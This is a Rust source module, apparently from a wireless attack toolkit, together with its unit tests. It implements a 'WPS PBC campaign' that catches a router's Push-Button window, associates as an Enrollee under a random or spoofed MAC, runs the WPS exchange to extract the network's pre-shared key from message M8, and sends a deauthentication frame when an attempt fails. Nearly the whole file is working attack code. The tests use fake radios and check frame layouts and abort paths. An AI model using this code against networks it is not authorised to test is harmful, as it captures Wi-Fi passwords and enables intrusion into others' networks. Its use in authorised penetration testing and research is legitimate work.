//! `WpsPbcCampaign`: live orchestrator for opportunistic WPS Push-Button
//! capture (`campaigns/pbc.py`).
//!
//! Given an AP in (or entering) its PBC walk window, associate as an Enrollee
//! and run the [`WpsEnrollee`](crate::wps::WpsEnrollee) exchange to extract
//! the PSK from M8. This is the active piece the Scanner/Focus arming wires
//! to; detection itself is passive (`AccessPoint::wps_pbc_active`).
//!
//! Typed differences from the baseline (plan §41.9):
//! - the baseline's `async with lease as iface` becomes an owned lease whose
//!   `Drop` releases the card (same enter/exit observable: arm on lease,
//!   clear on release);
//! - the baseline constructs `Association` directly; here the exchange is the
//!   injectable [`AssociationBuilder`] (the WPS enrollee trailer IE reaches it
//!   through `set_assoc_trailer_ies`, the baseline's `assoc_trailer_ies`
//!   constructor kwarg), and the enrollee attempt is the injectable
//!   [`EnrolleeAttempt`] (the baseline monkeypatches `WpsEnrollee`);
//! - the production transport stops inside the attempt seam, then the leaving
//!   deauth goes out on the raw interface before `Association::stop` (the
//!   baseline's `finally` order is deauth → transport.stop → assoc.stop;
//!   observably identical — `send_no_wait` never consults the RX callback);
//! - the baseline's `tx_observer` TX hook (a UI dashboard preview with no
//!   campaign caller outside `pbc.py`'s own tests) is not ported; Phase 11
//!   can wrap `RadioInterface` sends at the UI boundary if the dashboard
//!   needs it;
//! - `status_under_card`/`status_headlines` stay with the TUI layer (Phase
//!   11), like every other campaign's status rendering;
//! - ported from the live project HEAD (`9f018fe2`), which postdates the
//!   audit baseline `64be4a3e`: the live `capture()` resolves the client MAC
//!   up front (`our_mac or random_client_mac()`), guards a missing elected
//!   card (`"no card can reach channel"` — here the lease error), adopts the
//!   lease's active-monitor MAC after the settle wait, and logs the
//!   active-monitor warning plus the "Continuing anyway" line.

use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::thread;
use std::time::Duration;

use wifit3_protocol::deauth::build_client_leaving;
use wifit3_protocol::mac::random_client_mac;
use wifit3_protocol::wsc::{WPS_REQ_ENROLLEE, wps_assoc_ie};
use wifit3_types::models::AccessPoint;
use wifit3_types::newtypes::Channel;
use wifit3_wireless::radio::{LeaseSpec, RadioArray, RadioInterface};
use wifit3_wireless::station::{AssociationBuilder, LiveTransport, WlanTransport};

use crate::campaign::{Campaign, CampaignContext, LogWriter};
use crate::wps::WpsEnrollee;
use crate::wps::registrar::{AttemptOutcome, PinResult};

/// On the AP's channel before Auth: some routers advertise PBC before they're
/// actually ready (`SETTLE_S`).
const SETTLE: Duration = Duration::from_secs(1);
/// The baseline's `Association.associate()` default retry budget.
const ASSOC_ATTEMPTS: usize = 5;
/// Per-message receive window (the baseline's `msg_timeout=8.0`): a slow
/// 5 GHz AP needs ~4.6s to answer M6.
const MSG_TIMEOUT: Duration = Duration::from_secs(8);
/// EAPOL-Start-to-first-reply window (the baseline's `eapol_start_timeout=6.0`).
const EAPOL_START_TIMEOUT: Duration = Duration::from_secs(6);
/// Whole-attempt deadline (the baseline's `overall_timeout=40.0`).
const OVERALL_TIMEOUT: Duration = Duration::from_secs(40);
/// Each frame waits for the AP's ACK and resends up to this many times
/// (the baseline's `tx_ack=True, ack_resends=4`).
const ACK_RESENDS: usize = 4;

/// The enrollee attempt the campaign runs after associating: the real path
/// drives [`WpsEnrollee`] over a [`WlanTransport`]; tests inject a scripted
/// outcome (the baseline monkeypatches `WpsEnrollee`).
pub type EnrolleeAttempt =
    Box<dyn FnMut(&AccessPoint, [u8; 6], &mut dyn RadioInterface) -> AttemptOutcome + Send>;

/// Opportunistic WPS PBC capture: one enrollment attempt per run.
pub struct WpsPbcCampaign {
    array: Box<dyn RadioArray + Send>,
    target: AccessPoint,
    our_mac: [u8; 6],
    association_builder: AssociationBuilder,
    enrollee: Option<EnrolleeAttempt>,
    settle: Duration,
    outcome: Option<AttemptOutcome>,
}

impl WpsPbcCampaign {
    pub fn new(
        array: Box<dyn RadioArray + Send>,
        target: AccessPoint,
        association_builder: AssociationBuilder,
    ) -> Self {
        Self {
            array,
            target,
            our_mac: random_client_mac().expect("random client mac"),
            association_builder,
            enrollee: None,
            settle: SETTLE,
            outcome: None,
        }
    }

    /// Fixed client MAC override (the baseline's `our_mac` kwarg).
    pub fn with_our_mac(mut self, our_mac: [u8; 6]) -> Self {
        self.our_mac = our_mac;
        self
    }

    /// Override the pre-Auth settle wait (the baseline's test-patched
    /// `SETTLE_S`).
    pub fn with_settle(mut self, settle: Duration) -> Self {
        self.settle = settle;
        self
    }

    /// Inject the enrollee attempt (tests); the default drives the real
    /// [`WpsEnrollee`].
    pub fn with_enrollee<F>(mut self, enrollee: F) -> Self
    where
        F: FnMut(&AccessPoint, [u8; 6], &mut dyn RadioInterface) -> AttemptOutcome + Send + 'static,
    {
        self.enrollee = Some(Box::new(enrollee));
        self
    }

    /// The AP this campaign targets.
    pub fn target(&self) -> &AccessPoint {
        &self.target
    }

    /// The client MAC in play: the constructor's (or a random one) until the
    /// lease arms, then whatever MAC the card actually monitors with.
    pub fn our_mac(&self) -> [u8; 6] {
        self.our_mac
    }

    /// The attempt's verdict, once `loop_body` has finished.
    pub fn outcome(&self) -> Option<&AttemptOutcome> {
        self.outcome.as_ref()
    }

    /// One PBC enrollment attempt: the lease arms the card, the WPS enrollee
    /// trailer rides the Association Request, and a non-SUCCESS outcome sends
    /// a client-leaving deauth while the lease is still open.
    fn capture(&mut self, cx: &mut CampaignContext) -> AttemptOutcome {
        if cx.stopped() {
            return aborted("stopped before start");
        }
        // The lease enters active monitor + own-MAC registration + ACK tally
        // on lease, and clears all three (and restores the channel) on exit.
        let mut lease = match self.array.lease(LeaseSpec {
            channel: self.target.channel,
            bssid: Some(self.target.bssid),
            enable_rx_acks: true,
            active_monitor: true,
        }) {
            Ok(lease) => lease,
            // The baseline's `self.iface is None`: no card can reach the
            // channel, so there is nothing to lease.
            Err(_) => return aborted("no card can reach channel"),
        };
        if !self.settle.is_zero() {
            thread::sleep(self.settle);
        }
        // Adopt whatever MAC the card actually monitors with (the baseline
        // reads `lease.active_monitor_mac` after entering).
        if let Some(mac) = lease.active_monitor_mac() {
            self.our_mac = mac;
        }
        let wsc_2_0 = self.target.wps_version.as_deref() == Some("2.0");
        let trailer = wps_assoc_ie(WPS_REQ_ENROLLEE, wsc_2_0);
        let mut association = (self.association_builder)(lease.interface(), self.our_mac);
        association.set_assoc_trailer_ies(&trailer);
        association.start();
        // A card that can't HW-ACK a spoofed MAC still runs, just spammy.
        if let Some(warning) = lease.interface().active_monitor_warning() {
            cx.log(warning);
            cx.log("[dim]Continuing anyway (expect failures/timeouts)[/dim]");
        }
        let outcome = if cx.stopped() {
            aborted("stopped by user")
        } else {
            if !association.associate(ASSOC_ATTEMPTS) {
                let reason =
                    association.fail_reason().unwrap_or_else(|| "association rejected".to_string());
                cx.log(format!("assoc failed ({reason}); running EAPOL anyway"));
            }
            self.run_enrollee(cx, lease.interface())
        };
        // Abandoning a (possibly mid-exchange) attempt: tell the AP we're
        // leaving so it drops our EAP session. Sent while the lease is still
        // open (own MAC still registered), so our own leaving-deauth is
        // TA-dropped from the sink.
        if outcome.result != PinResult::Success {
            let leaving = build_client_leaving(&self.target.bssid.bytes(), &self.our_mac, true);
            let _ = lease.interface().send_no_wait(&leaving);
        }
        association.stop();
        drop(lease);
        outcome
    }

    /// Run the enrollee attempt: the injected seam when tests provide one,
    /// otherwise the production [`WpsEnrollee`] over a [`WlanTransport`].
    fn run_enrollee(
        &mut self,
        cx: &mut CampaignContext,
        iface: &mut dyn RadioInterface,
    ) -> AttemptOutcome {
        if self.enrollee.is_none() {
            let writer = cx.writer();
            let stop = cx.stop_signal();
            self.enrollee = Some(Box::new(move |ap, our_mac, iface| {
                live_pbc_enrollee(ap, our_mac, iface, writer.clone(), Arc::clone(&stop))
            }));
        }
        let target = &self.target;
        let our_mac = self.our_mac;
        let attempt = self.enrollee.as_mut().expect("enrollee attempt installed");
        attempt(target, our_mac, iface)
    }
}

impl Campaign for WpsPbcCampaign {
    fn key(&self) -> &'static str {
        "pbc"
    }

    fn stoppable(&self) -> bool {
        false
    }

    fn ineligible_reason(ap: &AccessPoint) -> Option<String>
    where
        Self: Sized,
    {
        if ap.is_hidden() { Some("hidden SSID: can't associate".to_string()) } else { None }
    }

    fn channel(&self) -> Option<Channel> {
        Some(self.target.channel)
    }

    fn loop_body(&mut self, cx: &mut CampaignContext) -> Result<(), String> {
        self.outcome = Some(self.capture(cx));
        Ok(())
    }
}

/// The production enrollee attempt: EAP/WSC over the lease's live interface
/// with the patient 5 GHz-timeout configuration (the baseline's
/// `msg_timeout=8, eapol_start_timeout=6, overall_timeout=40, tx_ack=True,
/// ack_resends=4`), tracing through the campaign's log sink and polling the
/// campaign's stop flag before each blocking recv.
fn live_pbc_enrollee(
    ap: &AccessPoint,
    our_mac: [u8; 6],
    iface: &mut dyn RadioInterface,
    mut writer: LogWriter,
    stop: Arc<AtomicBool>,
) -> AttemptOutcome {
    let bssid = ap.bssid.bytes();
    let wsc_2_0 = ap.wps_version.as_deref() == Some("2.0");
    let mut transport = WlanTransport::new(bssid, our_mac);
    transport.start(iface);
    let mut enrollee = WpsEnrollee::new(
        LiveTransport::new(&transport, iface),
        &bssid,
        &our_mac,
        ap.channel.get(),
        wsc_2_0,
    )
    .with_msg_timeout(MSG_TIMEOUT)
    .with_eapol_start_timeout(EAPOL_START_TIMEOUT)
    .with_overall_timeout(OVERALL_TIMEOUT)
    .with_tx_ack(true, ACK_RESENDS)
    .with_should_stop(move || stop.load(Ordering::SeqCst))
    .with_log(move |message| writer.call(message));
    let outcome = enrollee.run();
    drop(enrollee);
    transport.stop(iface);
    outcome
}

/// The baseline's `AttemptOutcome(PinResult.ABORTED, "<PBC>", detail=…)`.
fn aborted(detail: &str) -> AttemptOutcome {
    AttemptOutcome {
        result: PinResult::Aborted,
        pin: "<PBC>".to_string(),
        detail: detail.to_string(),
        ..AttemptOutcome::default()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io;
    use std::sync::Mutex;
    use std::sync::atomic::AtomicBool as TestAtomicBool;

    use wifit3_types::models::Client;
    use wifit3_types::newtypes::{Bssid, SsidBytes};
    use wifit3_wireless::radio::{RadioLease, RxCallback};
    use wifit3_wireless::station::{AssocState, Association};

    const BSSID: &str = "34:21:09:00:01:ff";
    /// The MAC the fake lease arms the card with (`_ARMED` in the baseline
    /// test): the campaign must adopt it.
    const ARMED_MAC: [u8; 6] = [0x02, 0x11, 0x22, 0x33, 0x44, 0x55];

    // ----- fakes ---------------------------------------------------------------

    #[derive(Default)]
    struct IfaceLog {
        plain_sends: Vec<Vec<u8>>,
    }

    #[derive(Clone)]
    struct FakeIface {
        log: Arc<Mutex<IfaceLog>>,
        warning: Option<String>,
    }

    impl FakeIface {
        fn new() -> Self {
            Self { log: Arc::default(), warning: None }
        }
        fn with_warning(warning: &str) -> Self {
            Self { log: Arc::default(), warning: Some(warning.to_string()) }
        }
        fn plain_sends(&self) -> Vec<Vec<u8>> {
            self.log.lock().unwrap().plain_sends.clone()
        }
    }

    impl RadioInterface for FakeIface {
        fn current_channel(&self) -> Channel {
            Channel::new(1)
        }
        fn set_channel(&mut self, _channel: Channel) -> io::Result<()> {
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> io::Result<()> {
            self.log.lock().unwrap().plain_sends.push(frame.to_vec());
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, _callback: RxCallback) -> u64 {
            0
        }
        fn unregister_rx_callback(&mut self, _id: u64) {}
        fn active_monitor_warning(&self) -> Option<String> {
            self.warning.clone()
        }
    }

    /// The lease release is observable: its `Drop` sets the shared flag (the
    /// baseline's `__aexit__` clearing fake MAC / ACK tally / channel).
    struct FakeLease {
        iface: FakeIface,
        released: Arc<TestAtomicBool>,
    }

    impl RadioLease for FakeLease {
        fn interface(&mut self) -> &mut dyn RadioInterface {
            &mut self.iface
        }
        fn active_monitor_mac(&self) -> Option<[u8; 6]> {
            Some(ARMED_MAC)
        }
        fn set_random_mac(&mut self) -> io::Result<[u8; 6]> {
            Ok(ARMED_MAC)
        }
    }

    impl Drop for FakeLease {
        fn drop(&mut self) {
            self.released.store(true, Ordering::SeqCst);
        }
    }

    struct FakeArray {
        ap: AccessPoint,
        iface: FakeIface,
        leased: Arc<Mutex<Vec<LeaseSpec>>>,
        released: Arc<TestAtomicBool>,
        lease_error: bool,
    }

    impl RadioArray for FakeArray {
        fn wait_until(
            &self,
            condition: &mut dyn FnMut() -> bool,
            _timeout: Duration,
            _poll: Duration,
        ) -> bool {
            condition()
        }
        fn lease(&self, spec: LeaseSpec) -> io::Result<Box<dyn RadioLease + Send>> {
            if self.lease_error {
                return Err(io::Error::other("no interface available to lease"));
            }
            self.leased.lock().unwrap().push(spec);
            Ok(Box::new(FakeLease {
                iface: self.iface.clone(),
                released: Arc::clone(&self.released),
            }))
        }
        fn access_point(&self, bssid: &str) -> Option<AccessPoint> {
            self.ap.bssid.to_string().eq_ignore_ascii_case(bssid).then(|| self.ap.clone())
        }
        fn clients(&self) -> Vec<(String, Client)> {
            Vec::new()
        }
        fn forged_macs(&self) -> Vec<String> {
            Vec::new()
        }
        fn guessid(&self, _ap: &AccessPoint) -> String {
            String::new()
        }
        fn decloak(
            &self,
            _ap: &AccessPoint,
            _ssid: &str,
            _method: &str,
            _reveal_frame: Option<Vec<u8>>,
        ) {
        }
        fn set_handshake_pmkid_akm(&self, _bssid: &str, _client_mac: &str, _akm: u8) {}
    }

    /// Scripted association: the verdict `associate` answers, the fail reason
    /// it reports, the trailer IEs the campaign set, and an optional hook run
    /// while the campaign sets the exchange up (the stop test sets the flag
    /// there — the baseline's stopped check follows the trailer/start setup).
    #[derive(Clone)]
    struct AssocScript {
        associated: bool,
        fail_reason: Option<String>,
        trailer: Arc<Mutex<Vec<u8>>>,
        on_setup: Option<Arc<dyn Fn() + Send + Sync>>,
    }

    impl AssocScript {
        fn new(associated: bool) -> Self {
            Self { associated, fail_reason: None, trailer: Arc::default(), on_setup: None }
        }
        fn failing(reason: &str) -> Self {
            Self {
                associated: false,
                fail_reason: Some(reason.to_string()),
                trailer: Arc::default(),
                on_setup: None,
            }
        }
        fn builder(&self) -> AssociationBuilder {
            let script = self.clone();
            Box::new(move |_iface: &mut dyn RadioInterface, _our_mac: [u8; 6]| {
                Box::new(ScriptedAssociation { script: script.clone() }) as Box<dyn Association>
            })
        }
    }

    struct ScriptedAssociation {
        script: AssocScript,
    }

    impl Association for ScriptedAssociation {
        fn start(&mut self) {}
        fn stop(&mut self) {}
        fn set_assoc_trailer_ies(&mut self, ies: &[u8]) {
            *self.script.trailer.lock().unwrap() = ies.to_vec();
            if let Some(hook) = &self.script.on_setup {
                hook();
            }
        }
        fn authenticate(&mut self) -> bool {
            true
        }
        fn auth_status(&self) -> Option<u16> {
            Some(0)
        }
        fn associate(&mut self, _attempts: usize) -> bool {
            self.script.associated
        }
        fn fail_reason(&self) -> Option<String> {
            self.script.fail_reason.clone()
        }
        fn associate_as(&mut self, _ssid_bytes: &[u8]) -> Option<u16> {
            Some(0)
        }
        fn state(&self) -> AssocState {
            AssocState::Associated
        }
        fn assoc_req_frame(&self, _ssid_bytes: &[u8]) -> Vec<u8> {
            Vec::new()
        }
    }

    // ----- fixtures --------------------------------------------------------------

    fn pbc_ap() -> AccessPoint {
        let mut ap = AccessPoint::new(Bssid::parse(BSSID).expect("bssid"));
        ap.ssid = Some("TESTPBC".to_string());
        ap.ssid_bytes = Some(SsidBytes::new(b"TESTPBC"));
        ap.channel = Channel::new(1);
        ap
    }

    fn aborted(detail: &str) -> AttemptOutcome {
        AttemptOutcome {
            result: PinResult::Aborted,
            pin: "<PBC>".to_string(),
            detail: detail.to_string(),
            ..AttemptOutcome::default()
        }
    }

    struct Builder {
        ap: AccessPoint,
        iface: FakeIface,
        script: AssocScript,
        outcome: AttemptOutcome,
        lease_error: bool,
        stop: Option<Arc<TestAtomicBool>>,
    }

    impl Builder {
        fn new(ap: AccessPoint, script: AssocScript, outcome: AttemptOutcome) -> Self {
            Self { ap, iface: FakeIface::new(), script, outcome, lease_error: false, stop: None }
        }
        fn iface(mut self, iface: FakeIface) -> Self {
            self.iface = iface;
            self
        }
        fn lease_error(mut self) -> Self {
            self.lease_error = true;
            self
        }
        fn stop(mut self, stop: Arc<TestAtomicBool>) -> Self {
            self.stop = Some(stop);
            self
        }
        fn build(self) -> Built {
            let Builder { ap, iface, script, outcome, lease_error, stop } = self;
            let array = FakeArray {
                ap: ap.clone(),
                iface: iface.clone(),
                leased: Arc::default(),
                released: Arc::default(),
                lease_error,
            };
            let leased = Arc::clone(&array.leased);
            let released = Arc::clone(&array.released);
            let campaign = WpsPbcCampaign::new(Box::new(array), ap, script.builder())
                .with_settle(Duration::ZERO)
                .with_enrollee(move |_ap, _our_mac, _iface| outcome.clone());
            Built {
                campaign,
                iface,
                leased,
                released,
                logs: Arc::default(),
                stop: stop.unwrap_or_default(),
            }
        }
    }

    struct Built {
        campaign: WpsPbcCampaign,
        iface: FakeIface,
        leased: Arc<Mutex<Vec<LeaseSpec>>>,
        released: Arc<TestAtomicBool>,
        logs: Arc<Mutex<Vec<String>>>,
        stop: Arc<TestAtomicBool>,
    }

    impl Built {
        fn run(mut self) -> (WpsPbcCampaign, Vec<String>) {
            let sink = Arc::clone(&self.logs);
            let mut cx = CampaignContext::new(
                Arc::clone(&self.stop),
                Box::new(move |message| sink.lock().unwrap().push(message)),
            );
            self.campaign.loop_body(&mut cx).expect("loop");
            let lines = self.logs.lock().unwrap().clone();
            (self.campaign, lines)
        }
    }

    // ----- tests -----------------------------------------------------------------

    /// Mirror of `test_pbc_capture_arms_and_restores_via_lease`: the lease
    /// arms channel + BSSID + RX-ACK + active monitor and releases on exit,
    /// the campaign adopts the armed MAC, the enrollee trailer rides the
    /// Association Request, and a non-SUCCESS outcome sends exactly one
    /// client-leaving deauth while the lease is still open.
    #[test]
    fn capture_arms_the_lease_and_leaves_on_non_success() {
        let outcome = aborted("x");
        let script = AssocScript::new(true);
        let built = Builder::new(pbc_ap(), script.clone(), outcome.clone()).build();
        let iface = built.iface.clone();
        let leased = Arc::clone(&built.leased);
        let released = Arc::clone(&built.released);
        let (campaign, logs) = built.run();

        let leased = leased.lock().unwrap().clone();
        assert_eq!(leased.len(), 1);
        assert_eq!(leased[0].channel, Channel::new(1));
        assert_eq!(leased[0].bssid, Some(Bssid::parse(BSSID).expect("bssid")));
        assert!(leased[0].enable_rx_acks);
        assert!(leased[0].active_monitor);
        assert!(released.load(Ordering::SeqCst));
        assert_eq!(campaign.our_mac(), ARMED_MAC);
        assert_eq!(*script.trailer.lock().unwrap(), wps_assoc_ie(WPS_REQ_ENROLLEE, false));

        let sent = iface.plain_sends();
        assert_eq!(sent.len(), 1);
        let frame = &sent[0];
        let ap_mac = Bssid::parse(BSSID).expect("bssid").bytes();
        assert_eq!(frame[0], 0xC0); // mgmt, subtype DEAUTH (0x0C << 4)
        assert_eq!(frame[1], 0x00);
        assert_eq!(&frame[4..10], &ap_mac); // addr1 = AP (receiver)
        assert_eq!(&frame[10..16], &ARMED_MAC); // addr2 = us (adopted MAC)
        assert_eq!(&frame[16..22], &ap_mac); // addr3 = AP (BSSID)
        assert_eq!(u16::from_le_bytes([frame[24], frame[25]]), 3); // reason = STA leaving
        assert_eq!(frame.len(), 26);

        assert_eq!(campaign.outcome(), Some(&outcome));
        assert!(logs.is_empty());
    }

    /// Mirror of `test_pbc_capture_success_skips_leaving_deauth`: a SUCCESS
    /// outcome keeps the session (no leaving-deauth), but the lease still
    /// releases on exit.
    #[test]
    fn success_keeps_the_session_without_a_leaving_deauth() {
        let outcome = AttemptOutcome {
            result: PinResult::Success,
            pin: "<PBC>".to_string(),
            psk: Some("secret".to_string()),
            ..AttemptOutcome::default()
        };
        let built = Builder::new(pbc_ap(), AssocScript::new(true), outcome.clone()).build();
        let iface = built.iface.clone();
        let released = Arc::clone(&built.released);
        let (campaign, _logs) = built.run();

        assert_eq!(campaign.outcome(), Some(&outcome));
        assert!(iface.plain_sends().is_empty());
        assert!(released.load(Ordering::SeqCst));
    }

    /// An assoc failure is logged and the enrollee runs anyway (the baseline's
    /// "running EAPOL anyway"); the attempt still leaves afterwards.
    #[test]
    fn association_failure_runs_the_enrollee_anyway() {
        let outcome = AttemptOutcome {
            result: PinResult::Timeout,
            pin: "<PBC>".to_string(),
            detail: "no EAP response".to_string(),
            ..AttemptOutcome::default()
        };
        let built =
            Builder::new(pbc_ap(), AssocScript::failing("auth timeout"), outcome.clone()).build();
        let iface = built.iface.clone();
        let (campaign, logs) = built.run();

        assert_eq!(campaign.outcome(), Some(&outcome));
        assert!(
            logs.iter().any(|line| line == "assoc failed (auth timeout); running EAPOL anyway")
        );
        assert_eq!(iface.plain_sends().len(), 1);
    }

    /// A card that can't HW-ACK a spoofed MAC logs the warning plus the
    /// "Continuing anyway" line, and the attempt still runs.
    #[test]
    fn monitor_warning_is_logged_and_the_attempt_continues() {
        let warning = "⚠  [orange1][bold]Active Monitor[/bold] not possible (hard-MAC) \
                       for [bold]RTL8192cu[/bold][/orange1]";
        let outcome = AttemptOutcome {
            result: PinResult::Timeout,
            pin: "<PBC>".to_string(),
            detail: "no EAP response".to_string(),
            ..AttemptOutcome::default()
        };
        let built = Builder::new(pbc_ap(), AssocScript::new(true), outcome.clone())
            .iface(FakeIface::with_warning(warning))
            .build();
        let (campaign, logs) = built.run();

        assert_eq!(campaign.outcome(), Some(&outcome));
        assert!(logs.iter().any(|line| line == warning));
        assert!(
            logs.iter()
                .any(|line| line == "[dim]Continuing anyway (expect failures/timeouts)[/dim]")
        );
    }

    /// A pre-set stop flag aborts before the lease (no card touched, nothing
    /// sent).
    #[test]
    fn stopped_before_start_aborts_without_a_lease() {
        let stop: Arc<TestAtomicBool> = Arc::new(TestAtomicBool::new(true));
        let built = Builder::new(pbc_ap(), AssocScript::new(true), aborted("x"))
            .stop(Arc::clone(&stop))
            .build();
        let iface = built.iface.clone();
        let leased = Arc::clone(&built.leased);
        let (campaign, _logs) = built.run();

        assert_eq!(campaign.outcome(), Some(&aborted("stopped before start")));
        assert!(leased.lock().unwrap().is_empty());
        assert!(iface.plain_sends().is_empty());
    }

    /// A stop requested while the exchange is being set up (the baseline's
    /// stopped check follows the trailer/start setup) aborts before the
    /// enrollee and still sends the leaving deauth.
    #[test]
    fn stopped_during_setup_aborts_and_still_leaves() {
        let stop: Arc<TestAtomicBool> = Arc::default();
        let mut script = AssocScript::new(true);
        let hook_stop = Arc::clone(&stop);
        script.on_setup = Some(Arc::new(move || hook_stop.store(true, Ordering::SeqCst)));
        let built = Builder::new(pbc_ap(), script, aborted("x")).stop(Arc::clone(&stop)).build();
        let iface = built.iface.clone();
        let (campaign, _logs) = built.run();

        assert_eq!(campaign.outcome(), Some(&aborted("stopped by user")));
        assert_eq!(iface.plain_sends().len(), 1);
    }

    /// A lease the array cannot serve reports "no card can reach channel"
    /// (the baseline's `self.iface is None` guard).
    #[test]
    fn lease_failure_reports_no_card_can_reach_channel() {
        let built =
            Builder::new(pbc_ap(), AssocScript::new(true), aborted("x")).lease_error().build();
        let (campaign, _logs) = built.run();

        assert_eq!(campaign.outcome(), Some(&aborted("no card can reach channel")));
    }

    /// The gates and button metadata the Focus row derives: hidden SSIDs are
    /// ineligible, the campaign has no button and is not stoppable.
    #[test]
    fn gates_and_metadata_match_the_baseline() {
        let hidden = AccessPoint::new(Bssid::parse(BSSID).expect("bssid"));
        assert_eq!(
            WpsPbcCampaign::ineligible_reason(&hidden),
            Some("hidden SSID: can't associate".to_string())
        );
        assert_eq!(WpsPbcCampaign::ineligible_reason(&pbc_ap()), None);

        let campaign = WpsPbcCampaign::new(
            Box::new(FakeArray {
                ap: pbc_ap(),
                iface: FakeIface::new(),
                leased: Arc::default(),
                released: Arc::default(),
                lease_error: false,
            }),
            pbc_ap(),
            AssocScript::new(true).builder(),
        );
        assert_eq!(campaign.key(), "pbc");
        assert_eq!(campaign.button_id(), None);
        assert!(!campaign.stoppable());
        assert_eq!(campaign.channel(), Some(Channel::new(1)));
    }
}
